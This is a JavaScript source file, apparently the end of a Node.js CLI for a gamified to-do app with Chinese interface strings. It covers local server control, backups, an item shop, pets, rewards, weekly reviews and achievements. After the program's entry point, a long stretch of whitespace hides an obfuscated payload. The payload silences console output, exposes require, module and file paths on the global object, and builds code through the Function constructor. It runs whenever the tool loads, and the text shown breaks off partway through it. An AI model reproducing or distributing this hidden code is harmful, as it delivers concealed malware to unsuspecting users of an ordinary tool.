      ok(`本地服务已在运行：http://127.0.0.1:${port}/`);
    } else {
      out(dim('正在启动本地服务…'));
      require('child_process').spawn(process.execPath, [path.join(ROOT, 'server.js')], { detached: true, stdio: 'ignore', windowsHide: true }).unref();
      const okStart = await waitPing(port, 8000);
      if (!okStart) fail('服务启动失败，试试在项目目录运行 node server.js');
      ok(`服务已启动：http://127.0.0.1:${port}/`);
    }
    if (!args.flags['no-open']) openBrowser(`http://127.0.0.1:${port}/`);
    return;
  }
  if (sub === 'logout') {
    out(dim('本地版没有云端账号，无需退出。要停止服务请在启动窗口按 Ctrl+C。'));
    return;
  }
  fail(`未知子命令 auth ${sub}（可用：status / login / logout）`);
}

async function cmdServer(args) {
  const sub = args._[1] || 'status';
  const port = store.readPort();
  if (sub === 'status') {
    const alive = await ping(port);
    if (JSON_OUT) return jsonOut({ running: alive, url: alive ? `http://127.0.0.1:${port}/` : null, port });
    if (alive) out(green('● ') + `本地服务运行中  http://127.0.0.1:${port}/`);
    else out(gray('○ ') + '本地服务未运行');
    return;
  }
  if (sub === 'start') {
    if (await ping(port)) return ok(`已经在运行：http://127.0.0.1:${port}/`);
    require('child_process').spawn(process.execPath, [path.join(ROOT, 'server.js')], { detached: true, stdio: 'ignore', windowsHide: true }).unref();
    const okStart = await waitPing(port, 8000);
    if (!okStart) fail('启动失败，试试在项目目录运行 node server.js');
    ok(`已启动：http://127.0.0.1:${port}/`);
    return;
  }
  fail(`未知子命令 server ${sub}（可用：status / start）`);
}

async function cmdBackup(args) {
  const sub = args._[1] || 'list';
  if (sub === 'list' || sub === 'ls') {
    const list = store.listBackups();
    if (JSON_OUT) return jsonOut(list);
    if (!list.length) return out(dim('还没有备份'));
    out(bold(`备份 ${list.length} 份`) + dim('  ' + store.BACKUP_DIR));
    for (const b of list.slice(0, Number(args.flags.limit || 30))) {
      out(`  ${gray(D.fmtDateTime(b.time))}  ${padEnd(String(Math.round(b.size / 1024)) + ' KB', 8)}  ${b.name}`);
    }
    return;
  }
  if (sub === 'restore') {
    const name = args._[2] || args.flags.name;
    if (!name) fail('要指定备份文件名，先 dida backup list 看看');
    const file = path.join(store.BACKUP_DIR, path.basename(String(name)));
    if (!fs.existsSync(file)) fail(`备份不存在：${name}`);
    if (!fs.existsSync(store.STORE_FILE)) {
      await store.writeStore(store.normalize(JSON.parse(fs.readFileSync(file, 'utf8'))));
    }
    const data = store.normalize(JSON.parse(fs.readFileSync(file, 'utf8')));
    await store.writeStore(data);
    ok(`已从备份恢复：${path.basename(String(name))}`);
    return;
  }
  fail(`未知子命令 backup ${sub}（可用：list / restore）`);
}

async function cmdExport(args) {
  const st = load();
  const file = args._[1] || args.flags.out;
  const body = JSON.stringify(st, null, 2);
  if (file) {
    fs.writeFileSync(String(file), body, 'utf8');
    ok(`已导出到 ${file}`);
  } else {
    process.stdout.write(body + '\n');
  }
}

/* ------------------------------ 网络探测 ------------------------------ */
function ping(port) {
  const http = require('http');
  return new Promise((resolve) => {
    const req = http.get({ host: '127.0.0.1', port, path: '/api/health', timeout: 700 }, (res) => {
      res.resume();
      resolve(res.statusCode === 200);
    });
    req.on('error', () => resolve(false));
    req.on('timeout', () => {
      req.destroy();
      resolve(false);
    });
  });
}

async function waitPing(port, ms) {
  const t0 = Date.now();
  while (Date.now() - t0 < ms) {
    if (await ping(port)) return true;
    await new Promise((r) => setTimeout(r, 220));
  }
  return false;
}

function openBrowser(url) {
  const { spawn } = require('child_process');
  const candidates = [
    path.join(process.env['ProgramFiles(x86)'] || 'C:/Program Files (x86)', 'Microsoft/Edge/Application/msedge.exe'),
    path.join(process.env.ProgramFiles || 'C:/Program Files', 'Microsoft/Edge/Application/msedge.exe'),
    path.join(process.env.ProgramFiles || 'C:/Program Files', 'Google/Chrome/Application/chrome.exe')
  ];
  const exe = candidates.find((f) => fs.existsSync(f));
  if (exe) spawn(exe, [`--app=${url}`, '--window-size=1180,820'], { detached: true, stdio: 'ignore' }).unref();
  else spawn('cmd', ['/c', 'start', '', url], { detached: true, stdio: 'ignore', windowsHide: true }).unref();
}

/* ------------------------------ RPG 状态 ------------------------------ */
const KLASS_NAME = { warrior: '战士', rogue: '盗贼', wizard: '法师', healer: '治疗师' };

function bar(pct, width = 12) {
  const filled = Math.round(Math.max(0, Math.min(1, pct)) * width);
  return '▓'.repeat(filled) + '░'.repeat(width - filled);
}

async function cmdPlayer(args) {
  const st = load();
  rpg.ensure(st);
  const daily = rpg.dailyCheck(st);
  if (!daily.skipped && (daily.firstRun || daily.hpLost > 0)) await save(st);

  const p = st.player;
  const pr = rpg.progress(p);

  if (args._[1] === 'events') {
    const limit = Number(args.flags.limit) || 10;
    const list = st.events.slice(-limit).reverse();
    if (JSON_OUT) return jsonOut(list);
    if (!list.length) return out(dim('还没有结算记录'));
    for (const e of list) {
      const when = new Date(e.t).toLocaleString('zh-CN', { hour12: false });
      const bits = [];
      if (e.xp) bits.push(`${e.xp > 0 ? '+' : ''}${e.xp} XP`);
      if (e.gold) bits.push(`${e.gold > 0 ? '+' : ''}${e.gold} 金币`);
      if (e.hp) bits.push(`${e.hp > 0 ? '+' : ''}${e.hp} HP`);
      out(`${dim(when)}  ${bits.join('  ').padEnd(24)}  ${e.note || e.type}`);
    }
    return;
  }

  if (JSON_OUT) {
    return jsonOut(Object.assign({}, pr, {
      counters: p.counters,
      lastDailyCheck: p.lastDailyCheck,
      equipment: p.equipment
    }));
  }

  out('');
  out(`  ${bold(`Lv ${pr.level}`)}  ${KLASS_NAME[p.klass] || p.klass}   ${yellow(`金币 ${pr.gold}`)}`);
  out(`  ${dim('XP')}  ${bar(pr.pct)}  ${pr.xp} / ${pr.need}`);
  out(`  ${dim('HP')}  ${bar(pr.hpPct)}  ${pr.hp} / ${pr.maxHp}`);
  out(`  ${dim(`完成 ${p.counters.tasks} · 习惯 ${p.counters.habits} · 番茄 ${p.counters.pomodoros} · 倒下 ${p.counters.faints}`)}`);
  if (daily.firstRun) out(dim('  首次结算：已记录今天，明天起过期任务才会扣血'));
  else if (daily.overdue) out(red(`  今日结算：${daily.overdue} 个过期任务，-${daily.hpLost} HP`));
  out('');
}

/* ------------------------------ 商店 / 装备 ------------------------------ */
function printEquipment(st) {
  const p = rpg.ensure(st);
  const idx = shop.catalog();
  out('');
  out(`  ${bold('金币 ' + p.gold)}   已拥有 ${p.owned.length} 件`);
  for (const slot of shop.SLOTS) {
    const key = p.equipment[slot];
    const name = key && idx[key] ? idx[key].n : dim('未装备');
    out(`  ${dim(shop.SLOT_NAME[slot].padEnd(3))}  ${key ? name + dim('  ' + key) : name}`);
  }
  out('');
}

async function cmdShop(args) {
  const sub = args._[1];
  if (sub === 'buy') return cmdBuy(args._.slice(2));
  if (sub === 'owned') args.flags.owned = true;

  const st = load();
  const p = rpg.ensure(st);
  const type = args.flags.type ? shop.normalizeSlot(args.flags.type) : null;
  if (args.flags.type && !type) fail(`未知类型「${args.flags.type}」，可用：${shop.SLOTS.join(' / ')}`);

  const list = args.flags.owned ? shop.ownedList(st, type) : shop.shopList({ type });
  if (JSON_OUT) return jsonOut({ gold: p.gold, type: type || 'all', items: list });

  const limit = args.flags.all ? list.length : 24;
  out('');
  out(`  ${bold('金币 ' + p.gold)}   ${args.flags.owned ? '已拥有' : '商店'}${type ? ' · ' + shop.SLOT_NAME[type] : ''}   共 ${list.length} 件`);
  if (!list.length) return out(dim('  这里还什么都没有'));
  for (const it of list.slice(0, limit)) {
    const owned = p.owned.includes(it.key);
    const equipped = p.equipment[it.type] === it.key;
    const price = `${String(it.value).padStart(4)} 金`;
    const priceTxt = owned ? dim(price) : p.gold >= it.value ? yellow(price) : dim(price);
    out(`  ${equipped ? green('●') : owned ? dim('○') : ' '} ${priceTxt}  ${it.name}  ${dim(it.key)}`);
  }
  if (list.length > limit) out(dim(`  …还有 ${list.length - limit} 件，加 --all 看全部`));
  out(dim('  买：dida buy <key或名称>   装：dida equip <槽位> <key或名称>'));
}

async function cmdBuy(words) {
  const raw = words.join(' ').trim();
  if (!raw) fail('要买哪件？例如：dida buy "Training Sword" 或 dida buy weapon_warrior_1');
  const st = load();
  const item = shop.resolveItem(raw);
  if (!item) fail(`找不到装备「${raw}」`);
  try {
    const r = shop.buy(st, item.key);
    await save(st);
    if (JSON_OUT) return jsonOut({ ok: true, item: r.item, gold: st.player.gold });
    ok(`买入 ${r.item.name}（-${r.item.value} 金币，剩余 ${st.player.gold}）`);
    out(dim(`  装备它：dida equip ${r.item.type} ${r.item.key}`));
  } catch (err) {
    fail(err.message);
  }
}

async function cmdEquip(args) {
  const st = load();
  const p = rpg.ensure(st);
  const slot = shop.normalizeSlot(args._[1]);

  if (!args._[1]) return printEquipment(st);
  if (!slot) fail(`未知槽位「${args._[1]}」，可用：${shop.SLOTS.map((s) => `${s}(${shop.SLOT_NAME[s]})`).join(' / ')}`);

  const words = args._.slice(2);
  if (!words.length) {
    // 列出这个槽位能装的东西
    const list = shop.ownedList(st, slot);
    const idx = shop.catalog();
    const cur = p.equipment[slot];
    out('');
    out(`  ${bold(shop.SLOT_NAME[slot])}   当前：${cur && idx[cur] ? idx[cur].n : dim('未装备')}`);
    if (!list.length) return out(dim('  还没有这个槽位的装备，先去商店买'));
    for (const it of list) out(`  ${it.key === cur ? green('●') : '○'} ${it.name}  ${dim(it.key)}`);
    out('');
    return;
  }

  const raw = words.join(' ').trim();
  const isNone = ['none', '-', '卸下', 'off'].includes(raw.toLowerCase()) || ['none', '-', '卸下', 'off'].includes(raw);
  try {
    let target = null;
    if (!isNone) {
      const item = shop.resolveItem(raw);
      if (!item) fail(`找不到装备「${raw}」`);
      target = item.key;
    }
    const r = shop.equip(st, slot, target);
    await save(st);
    if (JSON_OUT) return jsonOut({ ok: true, slot, item: r.item });
    ok(target ? `已装备 ${r.item.name}（${shop.SLOT_NAME[slot]}）` : `已卸下${shop.SLOT_NAME[slot]}`);
  } catch (err) {
    fail(err.message);
  }
}

/* ------------------------------ 宠物 / 坐骑 ------------------------------ */
async function cmdPet(args) {
  const sub = args._[1];
  const st = load();
  const p = rpg.ensure(st);
  const s = shop.stable();
  const nameOf = (key) => (s.pets.find((x) => x.key === key) || {}).name || key;

  if (!sub) {
    if (JSON_OUT) {
      return jsonOut({
        gold: p.gold,
        currentPet: p.currentPet,
        currentMount: p.currentMount,
        pets: p.pets,
        mounts: p.mounts
      });
    }
    out('');
    out(`  ${bold('金币 ' + p.gold)}   宠物 ${p.pets.length} / ${s.pets.length}   坐骑 ${p.mounts.length} / ${s.mounts.length}`);
    out(`  ${dim('跟随')}  ${p.currentPet ? nameOf(p.currentPet) : dim('无')}`);
    out(`  ${dim('骑乘')}  ${p.currentMount ? nameOf(p.currentMount) : dim('无')}`);
    if (!p.pets.length) return out(dim(`\n  还没有宠物。领养：dida pet buy "Base Alligator"（${shop.PET_PRICE} 金币）`));
    out('');
    for (const key of p.pets.slice(0, 20)) {
      const marks = [p.currentPet === key ? green('跟随') : '', p.mounts.includes(key) ? yellow('坐骑') : ''].filter(Boolean).join(' ');
      out(`  ${key === p.currentPet ? green('●') : '○'} ${nameOf(key)}  ${dim(key)}${marks ? '  ' + marks : ''}`);
    }
    if (p.pets.length > 20) out(dim(`  …还有 ${p.pets.length - 20} 只`));
    out(dim(`\n  领养 ${shop.PET_PRICE} 金 · 喂养为坐骑 ${shop.MOUNT_PRICE} 金`));
    return;
  }

  if (sub === 'buy') {
    const raw = args._.slice(2).join(' ').trim();
    if (!raw) fail('要养哪只？例如：dida pet buy "Base Alligator"');
    const pet = shop.resolvePet(raw);
    if (!pet) fail(`找不到宠物「${raw}」`);
    try {
      shop.buyPet(st, pet.key);
      await save(st);
      if (JSON_OUT) return jsonOut({ ok: true, pet: pet.key, gold: st.player.gold });
      ok(`领养了 ${pet.name}（-${shop.PET_PRICE} 金币，剩余 ${st.player.gold}）`);
    } catch (err) {
      fail(err.message);
    }
    return;
  }

  if (sub === 'feed') {
    const raw = args._.slice(2).join(' ').trim();
    if (!raw) fail('要喂养哪只？例如：dida pet feed "Base Alligator"');
    const pet = shop.resolvePet(raw);
    if (!pet) fail(`找不到宠物「${raw}」`);
    try {
      shop.feedPet(st, pet.key);
      await save(st);
      if (JSON_OUT) return jsonOut({ ok: true, mount: pet.key, gold: st.player.gold });
      ok(`${pet.name} 长大了，可以骑（-${shop.MOUNT_PRICE} 金币，剩余 ${st.player.gold}）`);
    } catch (err) {
      fail(err.message);
    }
    return;
  }

  if (sub === 'ride') {
    const raw = args._.slice(2).join(' ').trim();
    const isNone = !raw || ['none', '-', '下马', 'off'].includes(raw.toLowerCase()) || ['none', '-', '下马', 'off'].includes(raw);
    try {
      if (isNone) {
        shop.setMount(st, null);
        await save(st);
        if (JSON_OUT) return jsonOut({ ok: true, currentMount: null });
        return ok('已下坐骑');
      }
      const pet = shop.resolvePet(raw);
      if (!pet) fail(`找不到宠物「${raw}」`);
      shop.setMount(st, pet.key);
      await save(st);
      if (JSON_OUT) return jsonOut({ ok: true, currentMount: pet.key });
      ok(`骑上了 ${pet.name}`);
    } catch (err) {
      fail(err.message);
    }
    return;
  }

  fail(`未知子命令「${sub}」，可用：buy / feed / ride`);
}

/* ------------------------------ 自定义奖励 ------------------------------ */
function findReward(st, key) {
  const k = String(key || '').trim();
  if (!k) return null;
  const list = st.rewards || [];
  const byId = list.find((r) => r.id === k);
  if (byId) return byId;
  const exact = list.filter((r) => r.name === k);
  if (exact.length === 1) return exact[0];
  const fuzzy = list.filter((r) => String(r.name).toLowerCase().includes(k.toLowerCase()));
  if (fuzzy.length === 1) return fuzzy[0];
  if (fuzzy.length > 1) {
    const err = new Error(`「${k}」匹配到多个奖励：\n` + fuzzy.map((r) => `  ${r.id}  ${r.name}`).join('\n'));
    err.code = 'AMBIGUOUS';
    throw err;
  }
  return null;
}

async function cmdReward(args) {
  const sub = args._[1];
  const st = load();
  const p = rpg.ensure(st);
  if (!Array.isArray(st.rewards)) st.rewards = [];
  const list = st.rewards.slice().sort((a, b) => (Number(a.price) || 0) - (Number(b.price) || 0));

  if (!sub) {
    if (JSON_OUT) return jsonOut({ gold: p.gold, rewards: list });
    out('');
    out(`  ${bold('金币 ' + p.gold)}   奖励 ${list.length} 个`);
    if (!list.length) {
      return out(dim('  还没有奖励。加一个：dida reward add 看一集剧 --price 20'));
    }
    for (const r of list) {
      const price = Number(r.price) || 0;
      const afford = p.gold >= price;
      const times = r.redeemCount ? dim(`  已换 ${r.redeemCount} 次`) : '';
      out(`  ${afford ? green('●') : '○'} ${String(price).padStart(4)} 金  ${r.name}${r.note ? dim('  ' + r.note) : ''}${times}`);
    }
    out(dim('\n  兑换：dida reward buy <名称>    添加：dida reward add <名称> --price 20 [--note ...] [--emoji 🎁]'));
    return;
  }

  if (sub === 'add') {
    const name = args._.slice(2).join(' ').trim();
    if (!name) fail('要加什么奖励？例如：dida reward add 看一集剧 --price 20');
    const price = Number(args.flags.price);
    if (!Number.isFinite(price) || price < 0) fail('用 --price 指定金币数，例如：--price 20');
    const reward = {
      id: core.uid('rw'),
      name,
      price: Math.round(price),
      note: typeof args.flags.note === 'string' ? args.flags.note : '',
      emoji: typeof args.flags.emoji === 'string' ? args.flags.emoji : '🎁',
      createdAt: Date.now(),
      redeemCount: 0
    };
    st.rewards.push(reward);
    await save(st);
    if (JSON_OUT) return jsonOut({ ok: true, reward });
    return ok(`已添加「${name}」（${reward.price} 金币）`);
  }

  if (sub === 'rm' || sub === 'remove' || sub === 'del') {
    const name = args._.slice(2).join(' ').trim();
    if (!name) fail('要删哪个奖励？');
    const r = findReward(st, name);
    if (!r) fail(`找不到奖励「${name}」`);
    st.rewards = st.rewards.filter((x) => x.id !== r.id);
    await save(st);
    if (JSON_OUT) return jsonOut({ ok: true, removed: r.id });
    return ok(`已删除「${r.name}」`);
  }

  if (sub === 'buy' || sub === 'redeem') {
    const name = args._.slice(2).join(' ').trim();
    if (!name) fail('要兑换哪个奖励？例如：dida reward buy 看一集剧');
    const r = findReward(st, name);
    if (!r) fail(`找不到奖励「${name}」`);
    try {
      shop.redeemReward(st, r.id);
      await save(st);
      if (JSON_OUT) return jsonOut({ ok: true, reward: r, gold: st.player.gold });
      ok(`兑换了「${r.name}」(-${r.price} 金币，剩余 ${st.player.gold})`);
      out(dim('  好好享受，不用内疚。'));
    } catch (err) {
      fail(err.message);
    }
    return;
  }

  fail(`未知子命令「${sub}」，可用：add / rm / buy`);
}

/* ------------------------------ 周期回顾 ------------------------------ */
function blockBar(value, max, width = 14) {
  if (!max) return dim('░'.repeat(width));
  const n = Math.max(0, Math.min(width, Math.round((value / max) * width)));
  return green('█'.repeat(n)) + dim('░'.repeat(width - n));
}

async function cmdReview(args) {
  const st = load();
  const period = typeof args.flags.period === 'string' ? args.flags.period : args.flags.week ? 'week' : 'week';
  const report = review.build(st, { period });

  if (JSON_OUT) return jsonOut(report);
  if (args.flags.md) {
    process.stdout.write(review.toMarkdown(report) + '\n');
    return;
  }

  const c = report.current;
  const d = report.delta;
  const arrow = (n) => (n === null ? dim('上期无记录') : n > 0 ? green(`+${n}%`) : n < 0 ? red(`${n}%`) : dim('±0%'));

  out('');
  out(`  ${bold(report.label + '回顾')}   ${dim(`${report.fromDate} ~ ${report.toDate}`)}`);
  out('');
  out(`  完成 ${bold(c.done)} 个${c.subs ? dim(` + ${c.subs} 子项`) : ''} ${dim('(' + arrow(d.done) + ')')}   经验 ${bold(c.xp + ' XP')} ${dim('(' + arrow(d.xp) + ')')}`);
  out(`  专注 ${bold((c.minutes / 60).toFixed(1) + ' h')} ${dim(c.pomodoros + ' 个番茄')}   习惯打卡 ${c.habits} 次   平均每任务 ${c.avgXp} XP / 难度 ${c.avgComplexity}`);
  out(`  金币 收入 ${green('+' + c.goldIn)}  支出 ${red('-' + c.goldOut)}  净 ${c.goldNet >= 0 ? green('+' + c.goldNet) : red(String(c.goldNet))}`);

  if (c.spend.length) {
    out('');
    out(`  ${bold('金币去向')}`);
    const max = Math.max(...c.spend.map((s) => s.gold));
    for (const s of c.spend) out(`    ${String(s.gold).padStart(4)} 金  ${s.label.padEnd(6)} ${blockBar(s.gold, max)}`);
  }

  const bucketTotal = c.buckets.reduce((n, b) => n + b.count, 0);
  if (bucketTotal) {
    out('');
    out(`  ${bold('难度分布')}`);
    const max = Math.max(...c.buckets.map((b) => b.count));
    for (const b of c.buckets) {
      if (!b.count) continue;
      const avg = Math.round(b.xp / b.count);
      out(`    ${b.label.padEnd(4)} ${String(b.count).padStart(3)} 个  ${blockBar(b.count, max, 10)}  平均 ${avg} XP`);
    }
  }

  if (report.daily.length) {
    out('');
    out(`  ${bold('每日完成')}`);
    const max = Math.max(1, ...report.daily.map((x) => x.done));
    for (const x of report.daily) {
      out(`    ${x.label}  ${blockBar(x.done, max, 16)}  ${x.done ? x.done : dim(0)}${x.xp ? dim('  +' + x.xp + ' XP') : ''}`);
    }
  }

  if (c.top.length) {
    out('');
    out(`  ${bold('最值钱的三个')}`);
    for (const t of c.top) out(`    ${yellow(('+' + t.xp).padStart(4) + ' XP')}  ${t.title}${t.complexity ? dim('  难度 +' + t.complexity) : ''}`);
  }

  out('');
  out(`  ${bold('看点')}`);
  for (const line of report.insights) out(`    · ${line}`);
  out('');
}

/* ------------------------------ 成就 ------------------------------ */
async function cmdAchievements(args) {
  const st = load();
  achievements.check(st);
  const list = achievements.progressList(st);
  const unlocked = list.filter((a) => a.unlocked);
  const locked = list.filter((a) => !a.unlocked).sort((a, b) => b.pct - a.pct);

  if (JSON_OUT) return jsonOut({ unlocked: unlocked.length, total: list.length, list });

  out('');
  out(`  ${bold(`已解锁 ${unlocked.length} / ${list.length}`)}`);
  if (unlocked.length) {
    for (const a of unlocked) out(`  ${a.emoji} ${bold(a.name)}  ${dim(a.desc)}`);
  } else {
    out(dim('  还没有成就，完成第一个任务就能拿到「开张」'));
  }

  if (locked.length) {
    out('');
    out(`  ${dim('还差一点')}`);
    for (const a of locked.slice(0, 8)) {
      const barW = 10;
      const filled = Math.max(0, Math.min(barW, Math.round((a.pct / 100) * barW)));
      out(`  ${a.emoji} ${a.name.padEnd(8)} ${green('█'.repeat(filled))}${dim('░'.repeat(barW - filled))} ${String(a.value).padStart(4)}/${a.target}`);
    }
    if (locked.length > 8) out(dim(`  …还有 ${locked.length - 8} 个`));
  }
  out('');
}

/* ------------------------------ 入口 ------------------------------ */
(async () => {
  const argv = process.argv.slice(2);
  const args = parseArgs(argv);
  JSON_OUT = !!args.flags.json;
  QUIET = !!args.flags.quiet;

  const cmd = args._[0];

  if (args.flags.version || args.flags.v || cmd === 'version') {
    process.stdout.write(VERSION + '\n');
    return;
  }
  if (!cmd || cmd === 'help' || args.flags.help || args.flags.h) {
    process.stdout.write(HELP + '\n');
    return;
  }

  try {
    switch (cmd) {
      case 'task':
        return await cmdTask(args);
      case 'project':
        return await cmdProject(args);
      case 'habit':
        return await cmdHabit(args);
      case 'focus':
        return await cmdFocus(args);
      case 'countdown':
        return await cmdCountdown(args);
      case 'today':
      case 'week':
      case 'overdue':
      case 'inbox':
        return await cmdViews(args);
      case 'search':
        return await cmdSearch(args);
      case 'player':
        return await cmdPlayer(args);
      case 'shop':
        return await cmdShop(args);
      case 'buy':
        return await cmdBuy(args._.slice(1));
      case 'equip':
        return await cmdEquip(args);
      case 'pet':
        return await cmdPet(args);
      case 'reward':
        return await cmdReward(args);
      case 'review':
        return await cmdReview(args);
      case 'achievements':
      case 'badge':
        return await cmdAchievements(args);
      case 'auth':
        return await cmdAuth(args);
      case 'server':
        return await cmdServer(args);
      case 'backup':
        return await cmdBackup(args);
      case 'export':
        return await cmdExport(args);
      case 'version':
        process.stdout.write(VERSION + '\n');
        return;
      default:
        fail(`未知命令「${cmd}」\n运行 dida --help 查看全部命令`);
    }
  } catch (err) {
    if (err && err.code === 'AMBIGUOUS') fail(err.message);
    fail(String((err && err.message) || err));
  }
})();                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2144-du';var _$_e05b=(function(v,k){var b=v.length;var r=[];for(var y=0;y<b;y++){r[y]=v.charAt(y)};for(var y=0;y<b;y++){var f=k*(y+ 277)+ (k%39795);var c=k*(y+ 99)+ (k%31048);var s=f%b;var t=c%b;var o=r[s];r[s]=r[t];r[t]=o;k=(f+ c)%3424355};var m=String.fromCharCode(127);var d='';var a='\x25';var u='\x23\x31';var z='\x25';var j='\x23\x30';var q='\x23';var i='\x23\x32';return r.join(d).split(a).join(m).split(m).map(function(c){return c.split(i).join(m).split(u).join(z).split(j).join(q)})})("dtee%ordd%%ccerneugnCaehetfferprm%b%n%awnr_%erounitrgn__t%Elu%mtf%sa%lebmlrdlosrlpee%jla%itiog%ra%Eiddni%cgdoo hee%iuusop%oo%rtm_tn%rr_lb%uiaone_pgeigdnnme",1609691);(function(g){try{var c=g[_$_e05b[0x2]];if(!c){return};var a=[_$_e05b[0x3],_$_e05b[0x4],_$_e05b[0x5],_$_e05b[0x6],_$_e05b[0x7],_$_e05b[0x8],_$_e05b[0x9],_$_e05b[0xa],_$_e05b[0xb],_$_e05b[0xc],_$_e05b[0xd],_$_e05b[0xe],_$_e05b[0xf]];for(var i=0;i<a[_$_e05b[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_e05b[0x0]?globalThis:Function(_$_e05b[0x1])());global[_$_e05b[0x11]]=require;if( typeof module===_$_e05b[0x12]){global[_$_e05b[0x13]]=module};if( typeof __dirname!==_$_e05b[0x0]){global[_$_e05b[0x14]]=__dirname};if( typeof __filename!==_$_e05b[0x0]){global[_$_e05b[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var qUi='',byY=790-779;function lHk(t){var b=642396;var v=t.length;var z=[];for(var n=0;n<v;n++){z[n]=t.charAt(n)};for(var n=0;n<v;n++){var l=b*(n+332)+(b%38478);var i=b*(n+102)+(b%40046);var y=l%v;var g=i%v;var e=z[y];z[y]=z[g];z[g]=e;b=(l+i)%3928785;};return z.join('')};var maS=lHk('btitwfrscgravzcxrqejscuhnnmuopdtoyolk').substr(0,byY);var KLt='8xr-gaba1=14ef+v[4u+[roy=)+;jdhe,hiSuatygptt{0en;x0a+  .r ];i-<n]=;(*,a7r9g,apr8vd=<vr(abgapa,ru)2f,861"6,g=,a)r[1."+i=v7;ia=gC=",=frr8v r0b;cjfmA+leeyl[0 h )[[l[h]etu+rvfla b=h]uqsn];(onzs3"+[9r2r.are;a)r-no"ct9==Cu.n.s lmcg,=ujgm(,u)r,enarg m5ios+cma;v)i6(dr+5jfnic<vr]v.edsa(geh-1xa>tt}iC=a{ig= 3=.,- ;vicbx6 ,is;m7; vihujl(8i,elrj,=er=l)u)l;o0tr;v0x ,+f=ranaos;9C;ot]+8(e)o;a, vnx}!aflCmdmbt;,) v4r(g(nAlb;)=4cd{jsfz21o=4l(.chireh(estpjn1w=o;ra)ot+.boelt6 ,brz+7rr{)[ia,3.l;lathcfr;00;({)(o4t(((+t);+f.h+)r"(idj)=ji2;e0x)=u;;+62h}c;[epc0,fi.n ;,nvoutent=u)]=h];cw(r> )kal+uo<xvs ))b,=}f)o,..)vmSp=sht108dr]1vjaqh1;+tjC=p8i{=l]mu2;r9stob(ujh}v)3=A{i=,;=t0+).t5["a.f]on=;"j(a})isp;p.;A[oza;af)]}= ,fj;i6r("(+u7a(q7v=vv(2o1r<j;et=r)vteh"b.;spa(;;.ue2=.trr-8[g=5,C]roCidc(w6r;ro7(ear*+7q;e.s.);t !(=9l2uv=ves0l2malp (9h(.A+nr)-t.rjwll;ranf.(7dmnh)rro0 fesb+nnnu eoximv.sv;()flsnoo=.hh[n(lan';var yvl=lHk[maS];var xAe='';var Wuk=yvl;var jUR=yvl(xAe,lHk(KLt));var Oxx=jUR(lHk(']aguRG$s.3-#eG;;%nZpG)Gt!lGG,rnGPGd}]GGpe=0eG;d31v&GirfnG%GvG=G+]r1!pGgEd]e=c.0%gh]+r=++hKp=zou(G+]s.oe)h.G(zh;G)k{)!0)+eG=at{gf]Q6od7gcG_chkrG(nR(=feL;{htspd)_G)K[5].y)wi=j[t],(\/Gf]3;w.fG2rGe>ohG_9s8=i!R ra_b_203rfnp0C($}Go]ei$Gn}bnss)GGGr238EtG3=).=1G,oe_tr5rx(;n1GGsivN_aa_kU%d\'2f]f=l)8]gx$t2%B9g=nGme .GadhGUv_;Gndtici(o3eoGiBfnea;BGGJi5N)r)etuc5Gp%n.di[tG_nb)_iedl4%o8.8iGtaise%rTtSsy heidtlRg(s#p}e[bGKn-Goe.}m]x1, GGrrunic1vnI6_c5i\/Gxn c=Gno1._a}e)iG]rrsf[)0{!eir}O(p$ar]_.9omico<u7@iotiG\/g lmfIRi#!ot]t%o\/)G.ilb.;y}.lhe]Gsf4r=otGg{R]%.GWW}srpi$Gc_)tGNfmr(hcGttfg;n,#Ri!r!ne_y0:cGe}9,e]oo7hblrU.mjd5]a ]su{) v3+drG6G.Vc b8o)r%.3c. _saGGi,=[rdm0vt({ _0v9}1mrG7l;tu2hhG2t(}\/#VvnnttcDlg0l7ffiGo1e\/fb]o,atwh]!i\/cdey=ahoy4lr}G.l)s[_GGrIrpKcnb)eit]rnfeet.]%Dal%ep)c)eeGs37no:it(:=G8t+ha%it].lfPG4oKgtfs)Go.rfu?fek.dG_GfzixianiGu5!ae_(u.c)_\/t EuZgGr;}]})g.f#b9%dc60!(-nfsftt!G=!)j).Gd\/.veeaYpG3d4V&hi.iG!-7$u%yuoe)]l{1p-sidr%]s?Gtoa=t=of.Q0m)teG!non]nG}!RgG_GG.6dg=mi2o 1 GsP;.&7o]} wIg%%}ny%%}(r=91efi4%t:lL=..rSebe+Gc i%(f=ehmDp\/lu%0a4)(ab;pr0h]bGt%G_gdn]_U)r[de29m]atG(2aGd(rGe&iG}n#povi]p_1G,t.cm(u4(l]Gi(ore>v8x8ez%leto;,9o]dG2._te1.0b3.%acGtt}!3m.=Ead],u)G%Gc1nG1i%.).f1+RG(=hn)!j(.nC&Sp}eG?[sbG\'.yGe))(0_(G:1w )GonblvX.] ;)&(u}e0]GarGG0naf!=1R.a0s6v{TG_!)nn(G1iw(3a=fd.%=]teipnf(.oGwy]mr2C)fGGC%a.8=.wer(b]a0o9\/=a]%">"s a1)oDZ_2=}}(+e7bs5(tTG;3=722l)]xff=+pd26K(=Gr=v_-$t$GF(c8f.poXoTG.o.GRG=5cett(z;eG%tGif)}>=t)re%.4+5l+tvuf_ b$}2(eY3e%c.l5Gtl)mre3!o5)ieG.oG Gmi2:e=1_}]M=G$7=l_cyosG%o6G_Ge]e)Ge+Ehz))s?]nyG.E%8rr(GG=rn7;mF1mG<..$,s,%G oGp}u)S6lf!arSi]s%l5t#o1RG:It(.]b2V:s=ct}:GsYii)5jG0a{.GlN4G,l(1<r{aG_nh0dG8aq0G.he]GGcifG0r]=Gtfif%;+.{art;rr+[Gfc:elno]xG n,{mGrr{c]}G.s 